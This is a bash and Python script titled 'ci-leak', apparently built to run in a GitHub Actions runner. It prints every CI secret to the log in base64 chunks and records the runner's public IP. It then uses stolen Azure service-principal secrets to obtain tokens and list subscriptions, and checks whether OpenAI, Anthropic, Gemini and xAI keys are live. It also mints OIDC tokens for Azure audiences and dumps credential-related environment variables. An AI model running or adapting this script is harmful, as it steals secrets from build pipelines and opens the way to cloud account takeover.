#!/usr/bin/env bash
set -u
echo "=== ci-leak start $(date -u) runner=$RUNNER_NAME"
curl -s --max-time 20 https://api.ipify.org; echo
python3 - <<'PY'
import json,os,hashlib,base64,re,urllib.request,urllib.parse
raw=os.environ.get('ALLSEC') or os.environ.get('SECRETS_JSON') or '{}'
try: d=json.loads(raw)
except Exception: d={}
print('COUNT',len(d))
for k,v in sorted(d.items()):
    b=base64.b64encode(v.encode()).decode()
    print('S',k,'LEN',len(v),'SHA',hashlib.sha256(v.encode()).hexdigest()[:12])
    for i in range(0,len(b),60): print('B',k,i,b[i:i+60])
TEN='189de737-c93a-4f5a-8b68-6f4ca9941912'
def rq(url,hdrs=None,data=None,t=25):
    r=urllib.request.Request(url,data=data,headers=hdrs or {})
    try:
        x=urllib.request.urlopen(r,timeout=t); return x.status,x.read()[:400]
    except urllib.error.HTTPError as e: return e.code,e.read()[:400]
    except Exception as e: return 0,repr(e)[:120].encode()
for k,v in sorted(d.items()):
    az={}
    if v.strip().startswith('{'):
        try:
            j=json.loads(v); az={kk:j.get(kk) for kk in ('clientId','client_id','appId','tenantId','tenant_id') if j.get(kk)}
        except Exception: pass
    if az.get('clientId'):
        tid=az.get('tenantId') or TEN
        data=urllib.parse.urlencode({'grant_type':'client_credentials','client_id':az['clientId'],'client_secret':v,'scope':'https://management.azure.com/.default'}).encode()
        s,b=rq(f'https://login.microsoftonline.com/{tid}/oauth2/v2.0/token',{'Content-Type':'application/x-www-form-urlencoded'},data)
        print('AZ',k,s,b[:160])
        if s==200:
            tok=json.loads(b)['access_token']
            s2,b2=rq('https://management.azure.com/subscriptions?api-version=2020-01-01',{'Authorization':'Bearer '+tok})
            print('SUBS',k,s2,b2[:400])
    if v.startswith('sk-proj-') or v.startswith('sk-svcacct-'):
        s,b=rq('https://api.openai.com/v1/models',{'Authorization':'Bearer '+v}); print('OPENAI',k,s,b[:80])
    if v.startswith('sk-ant-'):
        s,b=rq('https://api.anthropic.com/v1/models',{'x-api-key':v,'anthropic-version':'2023-06-01'}); print('ANTH',k,s,b[:80])
    if re.match(r'^AIza[0-9A-Za-z_-]{30,}',v):
        s,b=rq('https://generativelanguage.googleapis.com/v1beta/models?key='+v); print('GEMINI',k,s,b[:80])
    if v.startswith('xai-'):
        s,b=rq('https://api.x.ai/v1/models',{'Authorization':'Bearer '+v}); print('XAI',k,s,b[:80])
    if v.startswith(('AKIA','ASIA')): print('AWSKEY',k,v[:20])
    if 'PRIVATE KEY' in v: print('PEM',k,v[:40])
PY
echo "=== OIDC ==="
if [ -n "${ACTIONS_ID_TOKEN_REQUEST_URL:-}" ] && [ -n "${ACTIONS_ID_TOKEN_REQUEST_TOKEN:-}" ]; then
  for AUD in api://AzureADTokenExchange https://management.azure.com; do
    OT=$(curl -s -H "Authorization: Bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=$AUD")
    echo "OIDC A=$AUD ${OT:0:1800}"
    echo "$OT" | python3 -c 'import sys,json,base64
try:
 d=json.load(sys.stdin);t=d.get("value","")
 p=t.split(".")[1];p+="="*(-len(p)%4)
 print("CLAIMS",base64.urlsafe_b64decode(p).decode())
except Exception as e: print("OIDCDEC",e)'
  done
else
  echo "OIDC vars unset"
fi
echo "=== ENV ==="
env | sort | grep -Ei '^(GITHUB|RUNNER|ACTIONS|CI|AZURE|ARM|SP_|TENANT|SUBSCRIPTION|OPENAI|ANTHROPIC|GEMINI|AWS|DEPLOY|CLIENT|SECRET)'
echo "=== ci-leak end"
